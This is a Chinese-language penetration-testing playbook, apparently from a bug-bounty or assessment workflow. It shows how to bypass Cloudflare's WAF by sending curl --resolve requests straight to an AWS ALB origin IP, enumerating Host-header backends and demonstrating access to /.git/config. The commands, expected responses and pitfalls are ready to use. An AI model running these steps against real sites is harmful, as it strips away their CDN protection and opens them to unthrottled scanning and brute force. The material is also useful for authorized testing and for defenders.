# AWS ALB 源站：按 Host 头暴露多套生产后端，直连绕过 Cloudflare WAF

## 适用面
主域在 Cloudflare 后，但源站是公网可达的 AWS ALB，ALB 用 Host 头做 listener rule 路由；
部分/全部生产子域的 Host 白名单留在 ALB 上。拿到 ALB IP 后可直接打源站。

## 前置
- 已知/可推导出 ALB 的 IP：TLS 证书 SAN 反查 + 子域解析对照（哪些子域不走 CDN）、
  证书透明日志、历史 DNS。
- 能自定义 Host：`curl -k --resolve <host>:443:<ALB_IP> https://<host>/`
  （SNI 与 Host 都是真实域名，源站 vhost 才命中）。本机有代理时 --resolve 无效，须 --noproxy '*'。
- 无需任何认证/令牌。

## 步骤
    # 1) 基线：未知 Host 走 ALB 默认 action
    curl -sk --noproxy '*' --resolve random-zzz.<domain>:443:<ALB_IP> https://random-zzz.<domain>/
    → HTTP/1.1 503, Server: awselb/2.0, Content-Length: 0
    # ⇒ 按 Host 路由，且不存在默认后端（关键判据）

    # 2) Host 白名单枚举：把候选子域逐个当 Host 打同一 IP
    for h in gateway-api api-<brand> panel-<brand> academy productores investments-gat; do
      curl -sk --noproxy '*' --resolve $h.<domain>:443:<ALB_IP> \
        -D hdr_$h.txt -o body_$h.txt https://$h.<domain>/ ;
    done
    # 按 Server 头分类：nginx=管理台源站 / Kestrel=自研 .NET API /
    #                 uvicorn=FastAPI / Next.js=官网
    # 非 503 且 Content-Length 非 0 = 该后端被该 ALB 直接服务

    # 3) 后端职能对照（同 ALB 不同 target group）
    GET /healthcheck → 含 "SqlServer" 依赖条目 = B2B 独立 API（与主网关不同的应用）；
    GET /           → 404 + Server: Kestrel，且 httpstatuses.io / httpstatuses.com 的差异可区分不同 Kestrel 应用。

    # 4) WAF 绕过证明（同一路径两条路对照）
    A) 走公网 CDN：https://panel-<brand>.<domain>/.git/config
       → 403 + Server: cloudflare + 数 KB 拦截页
    B) --resolve 到 ALB IP：同路径
       → 200 + Server: nginx + 正常页面字节数
    # ⇒ 可完全绕过 CDN 的 WAF / 速率限制 / bot 防护直达源站

## 影响
- 固化暴露源站 IP：CDN 不再起防护作用；
- 可直达管理台登录页/静态面、B2B 生产 API、官网 Next.js 源站，做不限速爆破/目录扫描；
- 泄露后端技术栈（nginx 版本、Kestrel/Next.js/FastAPI）与各 target group 的拆分。

## 阴性/边界（必做，防夸大）
- 内部 ALB 名（internal-*.elb.amazonaws.com）、grafana/jenkins 等内网名、
  通配 *.domain、纯 IP、localhost、HTTP/1.0 无 Host
  → 全部 503 + awselb/2.0 + 0B。
- ⇒ 不存在默认后端，也未能经 Host 头触达内网系统。报告里不要写「打进了内网」。

## 失败原因
1. --resolve 与代理同时用 → 代理按 Host 分流，拿不到源站；加 --noproxy '*'。
2. 没做未知 Host 基线 → 无法证明「按 Host 路由 / 无默认后端」。
3. 只看状态码不看字节数/Server → SPA 回落页或 CDN 错误页造成假阳性。
4. ALB IP 会轮换：隔天复测需重新解析或从证书反查。
5. 直接对 IP 发不带 Host 的请求（或 HTTP/1.0）→ 503，误判源站无业务。